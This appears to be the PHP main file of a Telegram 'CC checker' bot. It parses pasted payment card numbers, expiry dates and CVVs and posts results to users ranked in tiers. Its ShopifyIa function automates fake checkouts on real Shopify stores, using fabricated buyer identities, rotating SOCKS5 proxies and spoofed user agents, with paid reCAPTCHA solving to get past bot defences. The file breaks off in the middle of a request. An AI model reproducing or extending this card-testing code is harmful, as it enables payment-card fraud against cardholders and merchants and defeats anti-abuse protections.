<?php
ini_set("log_errors", TRUE);
ini_set("error_log", "./error_log.txt");

//error_reporting(E_ALL);
ignore_user_abort(true);
set_time_limit(0);

// Router para la consola web de Termux
$requestUri = $_SERVER['REQUEST_URI'] ?? '';
$path = parse_url($requestUri, PHP_URL_PATH);

if ($path === '/termux/execute.php' || $path === '/web/termux/execute.php') {
    require __DIR__ . '/web/termux/execute.php';
    exit;
}

if ($path === '/web/termux/' || $path === '/web/termux/index.html') {
    header('Content-Type: text/html; charset=UTF-8');
    header('Cache-Control: no-cache, no-store, must-revalidate');
    header('Access-Control-Allow-Origin: *');
    $consolePath = __DIR__ . '/web/termux/index.html';
    if (file_exists($consolePath)) {
        echo file_get_contents($consolePath);
    }
    exit;
}

if ($path === '/termux' || $path === '/termux/' || $path === '/termux/console') {
    header('Content-Type: text/html; charset=UTF-8');
    header('Cache-Control: no-cache, no-store, must-revalidate');
    header('Access-Control-Allow-Origin: *');
    
    $token = isset($_GET['token']) ? $_GET['token'] : '';
    $validToken = false;
    
    if (!empty($token)) {
        $sessionFile = __DIR__ . '/data/termux_sessions.json';
        if (file_exists($sessionFile)) {
            $sessions = json_decode(file_get_contents($sessionFile), true) ?? [];
            foreach ($sessions as $session) {
                if (isset($session['token']) && $session['token'] === $token && $session['expires'] > time()) {
                    $validToken = true;
                    break;
                }
            }
        }
    }
    
    $consolePath = __DIR__ . '/web/termux/index.html';
    if (file_exists($consolePath)) {
        $html = file_get_contents($consolePath);
        if ($validToken) {
            $script = "<script>window.TERMUX_AUTO_TOKEN = '" . htmlspecialchars($token, ENT_QUOTES) . "';</script>";
            $html = str_replace('</head>', $script . '</head>', $html);
        }
        echo $html;
    } else {
        echo '<h1>Consola no encontrada</h1>';
    }
    exit;
}

// Auto-configuración del webhook y base de datos al iniciar
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/auto_setup.php';
require_once __DIR__ . '/db_init.php';
autoConfigureWebhook();
checkDbInitialized();

// Solo limpiar buffer si existe
if (ob_get_level() > 0) {
    ob_end_clean();
}

// Solo enviar headers si no se han enviado
if (!headers_sent()) {
    header("Connection: close\r\n");
    header("Content-Encoding: none\r\n");
    header("Cache-Control: no-cache, no-store, must-revalidate");
    ob_start();
    echo 'OK';
    $size = ob_get_length();
    header("Content-Length: $size");
    ob_end_flush();
    flush();
}

// Liberar la conexión con Telegram inmediatamente para permitir peticiones concurrentes
if (function_exists('fastcgi_finish_request')) {
    fastcgi_finish_request();
}



// Ejemplo de una tarea larga

//do processing here

require __DIR__ . '/ProxyManager.php';
require __DIR__ . "/MultiHilos/CardProcessor.php";
require __DIR__ . "/Encryptions/Encryptions_Adyen.php";
require __DIR__ . '/Telegram.php';
require __DIR__ . '/UIHelper.php';
require __DIR__ . '/n9va.php';
require __DIR__ . '/CurlX.php';
require __DIR__ . '/userAgent.php';
require __DIR__ . '/Class_Base.php';
require __DIR__ . '/bypass.php';
require __DIR__ . '/NovaFormat.php';
require __DIR__ . '/Gen_Card.php';
require __DIR__ . '/vendor/autoload.php';
require __DIR__ . "/Capsolver/vendor/autoload.php";

use CapSolver\Solvers\Token\ReCaptchaV2;
use GuzzleHttp\Client;
use GuzzleHttp\Cookie\CookieJar;
use GuzzleHttp\Exception\GuzzleException;
use GuzzleHttp\RequestOptions;



function Command($text) { 
        $text = $text ?? '';
        $text = preg_replace('/\s+/', ' ', trim($text));
        preg_match('/^[\W]+([\w]+)\s*([\s\S]*)/iu', $text, $matches); 
        return [ 
            'command' => $matches[1] ?? null, 
            'data' => trim($matches[2] ?? '') 
        ]; 
    }


function traducir($texto,$idioma_destino) {
    // Si no hay idioma destino o es inglés, retornar texto original
    if (empty($idioma_destino) || $idioma_destino == 'en') {
        return $texto;
    }
    
    // ⚠️ CONFIGURAR API KEY EN config.php
    $google_api_key = getGoogleTranslateApiKey();
    
    // Si no hay API key, retornar texto original
    if (empty($google_api_key)) {
        return $texto;
    }
    
    $url = 'https://translation.googleapis.com/language/translate/v2?key=' . $google_api_key;
    $data = array(
        'q' => $texto,
        'target' => $idioma_destino,
        'format' => 'text'
    );
    
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    $response = curl_exec($ch);
    curl_close($ch);
    
    $result = json_decode($response, true);
    $translation = $result['data']['translations'][0]['translatedText'] ?? $texto;
    
    return $translation;
}

function isCardExpired($expiryMonth, $expiryYear) {
    // Obtén el mes y año actual
    $currentMonth = date('m');
    $currentYear = date('Y');

    // Convierte los valores a enteros
    $expiryMonth = (int)$expiryMonth;
    $expiryYear = (int)$expiryYear;
    $currentMonth = (int)$currentMonth;
    $currentYear = (int)$currentYear;

    // Verifica si la tarjeta ha expirado
    if ($expiryYear < $currentYear || ($expiryYear === $currentYear && $expiryMonth < $currentMonth)) {
        return true; // La tarjeta ha expirado
    }
    return false; // La tarjeta está vigente
}

function Textretries() {
    global $cc, $mes, $ano, $cvv, $maxRetries,$tiempo_inicial, $NameGater, $country, $emoji, $type, $brand, $scheme, $bank, $tiempo, $userId, $username, $Rank, $firstname;

$userRankInfo = getUserRankAndInfo($userId, $username, $firstname);
$displayUsername = $userRankInfo['username'];
$Rank = $userRankInfo['rank'];

$tiempo_final = microtime(true);
$tiempo = $tiempo_final - $tiempo_inicial;
$tiempo = substr($tiempo, 0, 2);

$template = "<b>Card ⤿  <code>$cc|$mes|$ano|$cvv</code> 
Status ⤿ An error occurred while finding the Token ⚠️
Response ⤿ Error after $maxRetries attempts
Gateway ⤿ $NameGater
──────────────────────
◈Country ⤿ <code>$country</code> $emoji
◈Type ⤿ <code>$type</code> 
◈Level ⤿ <code>$brand</code>
◈Vendor ⤿ <code>$scheme</code>
◈Bank ⤿ <code>$bank</code> 
──────────────────────
Time ⤿  $tiempo s
@IRUMACHK_BOT
Chk By ⤿ <a href='tg://user?id=$userId'>$displayUsername</a>[$Rank]</b>";
    
return $template;
}


$telegram = new Telegram(getenv('TELEGRAM_BOT_TOKEN') ?: '');



date_default_timezone_set('America/Bogota');
// ⚠️ CONFIGURACIÓN MOVIDA A config.php
// Renombrar database/config_example.php a config.php y configurar
require_once __DIR__ . '/config.php';
$Mi_Id = getOwnerId();
$botToken = getBotToken();
$website = "https://api.telegram.org/bot".$botToken;
$update = $telegram->getData() ?? [];
$cchatid2 = $update["callback_query"]["message"]["chat"]["id"] ?? null;
$callback_id = $update['callback_query']['id'] ?? null;
$messago = $update['callback_query']['message']['reply_to_message']['text'] ?? null;
$cmessage_id2 = $update["callback_query"]["message"]["message_id"] ?? null;
$cdata2 = $update["callback_query"]["data"] ?? null;
$idcallback_query = $update["callback_query"]["query_id"] ?? null;
$chatId = $update["message"]["chat"]["id"] ?? null; 
$timestamp = $update['message']['date'] ?? null;
$chatusername = $update["message"]["chat"]["username"] ?? null; 
$chatname = $update["message"]["chat"]["title"] ?? null; 
$gId = $update["message"]["from"]["id"] ?? null;
$userId = $update["message"]["from"]["id"] ?? null; 
$firstname = $update["message"]["from"]["first_name"] ?? null; 
$username = $update["message"]["from"]["username"] ?? null; 
$message = $update["message"]["text"] ?? ''; 
$new_chat_member = $update["message"]["new_chat_member"] ?? null;
$newusername = $update["message"]["new_chat_member"]["username"] ?? null;
$newgId = $update["message"]["new_chat_member"]["id"] ?? null;
$newfirstname = $update["message"]["new_chat_member"]["first_name"] ?? null;
$message_id = $update["message"]["message_id"] ?? null; 
$r_id = $update["message"]["reply_to_message"] ?? null;
$r_userId = $update["message"]["reply_to_message"]["from"]["id"] ?? null;  
$r_firstname = $update["message"]["reply_to_message"]["from"]["first_name"] ?? null;  
$r_username = $update["message"]["reply_to_message"]["from"]["username"] ?? null; 
$r_msg_id = $update["message"]["reply_to_message"]["message_id"] ?? null; 
$r_msg = $update["message"]["reply_to_message"]["text"] ?? ''; 
$sender_chat = $update["message"]["sender_chat"]["type"] ?? null; 
$query = $update["callback_query"] ?? [];
$CALL_TEXT_DATA = $query["data"] ?? null;
$queryId = $query["id"] ?? null;
$queryUserId = $query["from"]["id"] ?? null;
$queryName = $query["from"]["first_name"] ?? null;
$CALL_CHAT_MESSAGE_ID = $query["message"]["message_id"] ?? null;
$CALL_CHAT_ID = $query["message"]["chat"]["id"] ?? null;
$queryOriginId = $query["message"]["reply_to_message"]["from"]["id"] ?? null;
$q_msg = $query["message"]["reply_to_message"]["text"] ?? '';


//------------------------------- BD Class -------------------------------
// ⚠️ CONFIGURACIÓN MOVIDA A config.php
$dbConfig = getDbConfig();
$base_bot = new Database($dbConfig['host'], $dbConfig['username'], $dbConfig['password'], $dbConfig['database'], $dbConfig['port']);
//------------------------------- Finish -------------------------------

#.... Roles ...#
// Las constantes ya están definidas en config.php

// Define the function to forward a message to all groups

function CorreLatidBraintre($num) {
        $alphabet = 'abcdefghijklmnopqrstuvwxyz1234567890';
        $pass = array();
        $alphaLength = strlen($alphabet) - 1;
        for ($i = 0; $i < $num; $i++) {
        $n = rand(0, $alphaLength);
        $pass[] = $alphabet[$n];}
        return implode($pass);}
        



// Conexión PostgreSQL (Replit Database)
$roles = getDbConnection();
if (!$roles) {
    error_log("Error de conexión PostgreSQL");
}

//------------------------------- Auto Registro de Usuarios -------------------------------
require_once __DIR__ . '/Tool/auto_register.php';
if (!empty($userId) && !empty($message)) {
    autoRegisterUser();
}
//------------------------------- Finish -------------------------------

//------------------------------- Comandos Extra (Premium list, etc) -------------------------------
require __DIR__ . '/Tool/antiscript.php';
require __DIR__ . '/Tool/termux.php';
//------------------------------- Finish -------------------------------

function obtenerTodosLosValores() {
    global $roles;
    $sql = "SELECT * FROM Contador";
    $result = @pg_query($roles, $sql);
    $values = array();

    if ($result && pg_num_rows($result) > 0) {
        while ($row = pg_fetch_assoc($result)) {
            $values[] = $row;
        }
    }
    return $values;
}

function IdiomaUser($user){ 
        global $roles;
        $user = pg_escape_string($roles, $user);
        $veripremium = "SELECT idioma FROM prmiumtime WHERE userid='$user'"; 
        $res = @pg_query($roles, $veripremium); 
        if ($res && pg_num_rows($res) != 0) { 
            while ($fila = pg_fetch_array($res)) { 
                return $fila['idioma']; 
        } 
    }else{
        return False;
    }}


function deleteIdFromFile($id) {
    $filename = "Tool/data.txt";
    
    if (!file_exists($filename)) {
        return false;
    }
    
    $tempfile = tempnam(sys_get_temp_dir(), 'tempfile');

    $file = @fopen($filename, "r");
    $temp = @fopen($tempfile, "w");

    if ($file && $temp) {
        $found = false;

        while (($line = fgets($file)) !== false) {
            $parts = explode("|", $line);

            if ($parts[0] == $id) {
                $found = true;
                continue;
            }

            fwrite($temp, $line);
        }

        fclose($file);
        fclose($temp);

        if ($found) {
            // Reemplazar el archivo original con el temporal solo si se encontró la ID
            rename($tempfile, $filename);
        } else {
            // Eliminar el archivo temporal si la ID no fue encontrada
            unlink($tempfile);
        }

        return $found;
    } else {
        // Manejar el error al abrir archivos
        return false;
    }
}





function verificarDisponible($conexion, $userid) {
    $userid = pg_escape_string($conexion, $userid);
    $sql = "SELECT COUNT(*) as disponible FROM Amx_cookie WHERE userid='$userid';";
    $resultado = @pg_query($conexion, $sql);

    if ($resultado) {
        $fila = pg_fetch_assoc($resultado);
        return $fila['disponible'];
    } else {
        return -1;
    }
}


function eliminarRegistrosAntiguos() {
    global $roles;
    $tiempoActual = time();

    $sql = "SELECT timedate, userid FROM prmiumtime";
    $result = @pg_query($roles, $sql);

    if ($result && pg_num_rows($result) > 0) {
        while ($row = pg_fetch_assoc($result)) {
            $timedate = $row["timedate"];
            $userid = $row["userid"];

            if ($timedate < $tiempoActual) {
                file_get_contents("https://api.telegram.org/bot" . getBotToken() . "/kickChatMember?chat_id=-1001711130201&user_id=$userid");
                $userid_escaped = pg_escape_string($roles, $userid);
                $sqlDelete = "DELETE FROM prmiumtime WHERE userid = '$userid_escaped'";
                $deleteResult = @pg_query($roles, $sqlDelete);
                if (!$deleteResult) {
                    logsummary("Error al eliminar registro para el usuario con ID $userid");
                }                
                logsummary("Registro antiguo eliminado y usuario expulsado con éxito para el usuario con ID $userid.");
            }
        }
        logsummary("Registros antiguos eliminados y usuarios expulsados con éxito.");
    } else {
        logsummary("No se encontraron registros antiguos.");
    }
}



function Contador($gateway) {
    global $roles;
    $gateway_escaped = pg_escape_string($roles, $gateway);
    $sql = "SELECT * FROM Contador WHERE Gateway = '$gateway_escaped'";
    $result = @pg_query($roles, $sql);
    
    if ($result && pg_num_rows($result) > 0) {
        $row = pg_fetch_assoc($result);
        $utlz = $row['utlz'] + 1;
        $sql = "UPDATE Contador SET Utlz = $utlz WHERE Gateway = '$gateway_escaped'";
        @pg_query($roles, $sql);
    } else {
        $sql = "INSERT INTO Contador (Gateway, Utlz) VALUES ('$gateway_escaped', 1)";
        @pg_query($roles, $sql);
    }
    
}


function is_valid_year($ano)
{
        if (empty($ano) || !is_numeric($ano)) return false;
        
        $len = strlen($ano);
        if ($len == 4 || $len == 2) {
                $anoNum = intval($ano);
                if (($anoNum >= 23 && $anoNum <= 40) || ($anoNum >= 2023 && $anoNum <= 2040)) return true;
                return false;
        } else {
                return false;
        }
}
function Is_ValidMes($mes)
{
        if (empty($mes) || !is_numeric($mes)) return false;
        
        if (strlen($mes) <= 2) {
                $mesNum = intval($mes);
                if ($mesNum >= 1 && $mesNum <= 12) return true;
                return false;
        } else {
                return false;
        }
}



function TypeCard($input){
        if(empty($input) || !is_string($input) || strlen($input) < 1) return false;
        if(!ctype_digit($input)) return false;
        $firstDigit = intval($input[0]);
        if($firstDigit >= 3 && $firstDigit <= 6) return true;
        return false;
}
function NumberLeng($input){
        if(empty($input) || !is_string($input) || !ctype_digit($input)) return false;
        $len = strlen($input);
        if(!TypeCard($input)) return false;
        $firstDigit = intval($input[0]);
        if ($firstDigit == 3) {
                return ($len == 15);
        } else {
                return ($len == 16);
        }
}
function cleanData($input){
        $input = str_replace(['CVV2', 'cvv2'], ' ', $input);
        $input = preg_replace("/\r|\n/", ' ', $input);
        $input = preg_replace("/[^0-9]/", ' ', $input);
        $input = preg_replace('/\s+/', ' ', $input);
        $input = trim($input, ' ');
        return $input;
}

function Parser1($input){
        $input = cleanData($input);
        $input = explode(' ', $input);
        
        $input = array_pad($input, 6, '');

        $card = [];

        if (NumberLeng($input[0])) {
                $card['card'] = $input[0];
        }elseif (NumberLeng($input[1])) {
                $card['card'] = $input[1];
        }elseif (NumberLeng($input[2])) {
                $card['card'] = $input[2];
        }elseif (NumberLeng($input[3])) {
                $card['card'] = $input[3];
        }elseif (NumberLeng($input[4])) {
                $card['card'] = $input[4];
        }elseif (NumberLeng($input[5])) {
                $card['card'] = $input[5];
        }

        if (isset($card['card']) && !empty($card['card']) && isset($card['card'][0]) && $card['card'][0] == 3) {
                $card['Amex'] = true;
        }else{
                $card['Amex'] = false;
        }
        
    if(Is_ValidMes($input[0])){
        $card["MES"] = $input[0];
    }elseif(Is_ValidMes($input[1])){
        $card["MES"] = $input[1];
    }elseif(Is_ValidMes($input[2])){
        $card["MES"] = $input[2];
    }elseif(Is_ValidMes($input[3])){
        $card["MES"] = $input[3];
    }elseif(Is_ValidMes($input[4])){
        $card["MES"] = $input[4];
    }elseif(!empty($input[1]) && strlen($input[1]) >= 2 && Is_ValidMes(substr($input[1], 0, 2))){
        $card['MES'] = substr($input[1], 0, 2);
    }elseif(!empty($input[1]) && strlen($input[1]) >= 4 && Is_ValidMes(substr($input[1], 2, 2))){
        $card['MES'] = substr($input[1], 2, 2);
    }elseif(!empty($input[1]) && strlen($input[1]) >= 6 && Is_ValidMes(substr($input[1], 4, 2))){
        $card['MES'] = substr($input[1], 4, 2);
    }

    if(is_valid_year($input[0])){
        $card["ANO"] = $input[0];
    }elseif(is_valid_year($input[1])){
        $card["ANO"] = $input[1];
    }elseif(is_valid_year($input[2])){
        $card["ANO"] = $input[2];
    }elseif(is_valid_year($input[3])){
        $card["ANO"] = $input[3];
    }elseif(is_valid_year($input[4])){
        $card["ANO"] = $input[4];
    }elseif(!empty($input[1]) && strlen($input[1]) >= 2 && is_valid_year(substr($input[1], 0, 2))){
        $card['ANO'] = substr($input[1], 0, 2);
    }elseif(!empty($input[1]) && strlen($input[1]) >= 4 && is_valid_year(substr($input[1], 2, 2))){
        $card['ANO'] = substr($input[1], 2, 2);
    }elseif(!empty($input[1]) && strlen($input[1]) >= 6 && is_valid_year(substr($input[1], 4, 2))){
        $card['ANO'] = substr($input[1], 4, 2);
    }
#--------------------------------CVV AMEX--------------------------#

    if(isset($card["ANO"]) && strlen($card["ANO"]) == 2) {
        $yearVal = intval($card["ANO"]);
        if($yearVal >= 23 && $yearVal <= 99) {
            $card["ANO"] = "20" . str_pad($card["ANO"], 2, "0", STR_PAD_LEFT);
        } elseif($yearVal >= 0 && $yearVal <= 40) {
            $card["ANO"] = "20" . str_pad($card["ANO"], 2, "0", STR_PAD_LEFT);
        }
    }
    
    $ano = $card["ANO"] ?? '';
    
    if(isset($card["Amex"]) && $card["Amex"] == true){

        if (!empty($input[0]) && strlen($input[0]) == 4 && $input[0] != $ano) {
                $card["CVV"] = $input[0];
        }elseif (!empty($input[1]) && strlen($input[1]) == 4 && $input[1] != $ano) {
                $card["CVV"] = $input[1];
        }elseif (!empty($input[2]) && strlen($input[2]) == 4 && $input[2] != $ano) {
                $card["CVV"] = $input[2];
        }elseif (!empty($input[3]) && strlen($input[3]) == 4 && $input[3] != $ano) {
                $card["CVV"] = $input[3];
        }elseif (!empty($input[4]) && strlen($input[4]) == 4 && $input[4] != $ano) {
                $card["CVV"] = $input[4];
        }elseif (!empty($input[5]) && strlen($input[5]) == 4 && $input[5] != $ano) {
                $card["CVV"] = $input[5];
        }elseif (!empty($input[0]) && strlen($input[0]) == 4) {
                $card["CVV"] = $input[0];
        }elseif (!empty($input[1]) && strlen($input[1]) == 4) {
                $card["CVV"] = $input[1];
        }elseif (!empty($input[2]) && strlen($input[2]) == 4) {
                $card["CVV"] = $input[2];
        }elseif (!empty($input[3]) && strlen($input[3]) == 4) {
                $card["CVV"] = $input[3];
        }elseif (!empty($input[4]) && strlen($input[4]) == 4) {
                $card["CVV"] = $input[4];
        }elseif (!empty($input[5]) && strlen($input[5]) == 4) {
                $card["CVV"] = $input[5];
        }

    }else{

        if(!empty($input[0]) && strlen($input[0]) == 3) {
                $card["CVV"] = $input[0];
        }elseif (!empty($input[1]) && strlen($input[1]) == 3) {
                $card["CVV"] = $input[1];
        }elseif (!empty($input[2]) && strlen($input[2]) == 3) {
                $card["CVV"] = $input[2];
        }elseif (!empty($input[3]) && strlen($input[3]) == 3) {
                $card["CVV"] = $input[3];
        }elseif (!empty($input[4]) && strlen($input[4]) == 3) {
                $card["CVV"] = $input[4];
        }elseif (!empty($input[5]) && strlen($input[5]) == 3) {
                $card["CVV"] = $input[5];
        }

    }

    if (empty($card['card']) || empty($card['MES']) || empty($card['ANO']) || empty($card['CVV'])) {
        $card['valid'] = "ERROR";
    } else {
        $card['valid'] = "OK";
    }

        return $card;
}


function is_Antispma($userId, $chatId, $messageId, $keyboard) {
    global $telegram;
    $antispmatim = antispamCheck($userId);

    if ($antispmatim !== false) {
        $content = array('chat_id' => $chatId, 'reply_to_message_id' =>$messageId,'parse_mode'=>'HTML', 'text' => "<b>[ANTI SPAM] Try again after $antispmatim</b><b>s</b>.");
        $telegram->sendMessage($content);
        exit();
    }

    $antispmatimPremium = antispamCheckperemium($userId);

    if ($antispmatimPremium !== false) {
        $content = array('chat_id' => $chatId, 'reply_to_message_id' =>$messageId,'parse_mode'=>'HTML', 'text' => "<b>[ANTI SPAM] Try again after $antispmatimPremium</b><b>s</b>.");
        $telegram->sendMessage($content);
        exit();
    }
}




function RandStri($num) {
    $alphabet = 'abcdefghijklmnopqrstuvwxyz';
    $pass = array();
    $alphaLength = strlen($alphabet) - 1;
    for ($i = 0; $i < $num; $i++) {
    $n = rand(0, $alphaLength);
    $pass[] = $alphabet[$n];}
    return implode($pass);}

function obtenerDatoAleatorio($archivo) {

$lineas = file($archivo, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);

$lineaAleatoria = $lineas[array_rand($lineas)];

$datoAleatorio = json_decode($lineaAleatoria, true);

return $datoAleatorio;
}




function ShopifyIa($url, $card ,$solver){


$separa = explode("|", $card);
$cc = $separa[0];
$mes = $separa[1];
$ano = $separa[2];
$cvv = $separa[3];


if ($mes < 10) {
    $mes = substr($mes, -1);
}

if(strlen($ano ) == 2 ){
  $ano = "20".$ano;
}

$pag_host = explode("/", $url)[2];

$socks5 = socks5();
$rotate = rotate();

$solver = null;



$json = file_get_contents("https://randomuser.me/api/?nat=us");
$data = json_decode($json, true);
$user = $data["results"][0];
$providers = array('gmail.com', 'hotmail.com', 'yahoo.com', 'outlook.com');
$provider = $providers[array_rand($providers)];
$email = strtolower($user["name"]["first"]) . strtolower($user["name"]["last"]) .rand(111,22299). '@' . $provider;
$firstname = $user["name"]["first"];
$lastname = $user["name"]["last"];
$phone = $user["phone"];



//Name Full: $firstname $lastname \n";
//Email: $email \n";
//URL: $url \n host: $pag_host\n";

$cookies = tempnam(sys_get_temp_dir(), 'cookie');


$user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.84 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.84 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; Pixel 6 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.84 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.4 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPad; CPU iPadOS 15_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.4 Mobile/15E148 Safari/605.1.15",
  ];
  
$ua = $user_agents[array_rand($user_agents)];

//user_agents: $ua \n";

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, 'https://'.$pag_host.'/products.json');
curl_setopt($ch, CURLOPT_USERAGENT, $ua);
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'GET');
$headers = array();
$headers[] = 'Host: '.$pag_host.'';
$headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
curl_setopt($ch, CURLOPT_TIMEOUT, 60);
curl_setopt($ch, CURLOPT_AUTOREFERER, true);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
$curl = curl_exec($ch);
$data = json_decode($curl, true);
foreach ($data['products'] as $product) {
    foreach ($product['variants'] as $variant) {
        if ($variant['available'] === true && floatval($variant['price']) > 20) {
            $variant_id = $variant['id'];
            break 2; 
        }
    }}


//variants: $variant_id \n";

if(empty($variant_id)){
    $resp = "No se encontró el producto";
    return $resp;
}

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, 'https://'.$pag_host.'/cart/add.js');
curl_setopt($ch, CURLOPT_USERAGENT, $ua);
curl_setopt($ch, CURLOPT_POST, 1);
$headers = array();
$headers[] = 'Host: '.$pag_host.'';
$headers[] = 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0';
$headers[] = 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8';
$headers[] = 'Origin: https://'.$pag_host.'';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
curl_setopt($ch, CURLOPT_TIMEOUT, 60);
curl_setopt($ch, CURLOPT_AUTOREFERER, true);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_POSTFIELDS, 'id='.$variant_id.'&quantity=1');
$curl = curl_exec($ch);

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, 'https://'.$pag_host.'/cart');
curl_setopt($ch, CURLOPT_USERAGENT, $ua);
$headers = array();
$headers[] = 'Host: '.$pag_host.'';
$headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_HEADER, 1);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
curl_setopt($ch, CURLOPT_TIMEOUT, 60);
curl_setopt($ch, CURLOPT_AUTOREFERER, true);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_POSTFIELDS, 'checkout=');
$curl = curl_exec($ch);
$TOKEN = GetStr($curl, 'authenticity_token" value="', '"');
$country = GetStr($curl, 'data-pure-numeric-postal-code="false" selected="selected" value="', '"');
$localization = GetStr($curl, 'localization=', ';');


$co = [
    "AU" => ["generator" => "World/au_address_generator", "country" => "Australia"],
    "US" => ["generator" => "usa_address_generator", "country" => "United States"],
    "CA" => ["generator" => "World/ca_address_generator", "country" => "Canada"],
    "UK" => ["generator" => "World/uk_address_generator", "country" => "United Kingdom"],
    "DE" => ["generator" => "World/Germany_address_generator", "country" => "Germany"],
];

$g = $co[$localization]['generator'];
$country = $co[$localization]['country'];


do {
    $get = file_get_contents("https://www.worldnamegenerator.com/$g");
    $street = trim(strip_tags(GetStr($get, '<td>Street', '</tr>')));
    $city = strtoupper(trim(strip_tags(GetStr($get, '<td>City', '</tr>'))));
    $regioncode = trim(strip_tags(GetStr($get, '<td>State/Province abbr', '</b></td>')));
    $state = trim(strip_tags(GetStr($get, '<td>State/Province full', '</b></td>')));
    $zip = trim(strip_tags(GetStr($get, '<td>Zip Code/Postal code', '</tr>')));
    
} while ($street === null || $city === null || $regioncode === null || $state === null || $zip === null);
echo "Street: $street\n";
echo "City: $city\n";
echo "Region Code: $regioncode\n";
echo "State: $state\n";
echo "ZIP: $zip\n";


$url = curl_getinfo($ch, CURLINFO_EFFECTIVE_URL);

//url: $url \n Country : $country";

if(substr_count($curl, "grecaptcha.render")){
//Procesando solution...";
$SITEKEY = GetStr($curl, 'sitekey: "', '"');
$cursl = GetStr($curl, 'var recaptchaCallback = function() {', '//]]>');
$s = GetStr($cursl, "s: '", "'");


$data = [
    'clientKey' => CAPSOLVER_API_KEY,
    'task' => [
        'type' => 'ReCaptchaV2EnterpriseTaskProxyLess',
        'websiteURL' => $url,
        "websiteKey" => $SITEKEY,
        'enterprisePayload' =>  [
            "s" => $s
      ],
    ],
];

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://api.capsolver.com/createTask');
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_HTTPHEADER,  [
    'Host: api.capsolver.com',
    'Content-Type: application/json'
]);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
$curl = curl_exec($ch);
$js = json_decode($curl, true);
$taskId = $js["taskId"];

while (true) {

sleep(2);

$data = [
    'clientKey' => '',
    'taskId' => $taskId,
];


$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://api.capsolver.com/getTaskResult');
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_HTTPHEADER,  [
    'Host: api.capsolver.com',
    'Content-Type: application/json'
]);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
$curl = curl_exec($ch);
$js = json_decode($curl, true);
$status = $js["status"];

if ($status != "processing") {
    break;
}
}

$captcha = $js["solution"]['gRecaptchaResponse'];


//Finish ... recaptcha";
//\n";
//gRecaptchaResponse : $captcha";
//\n";

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
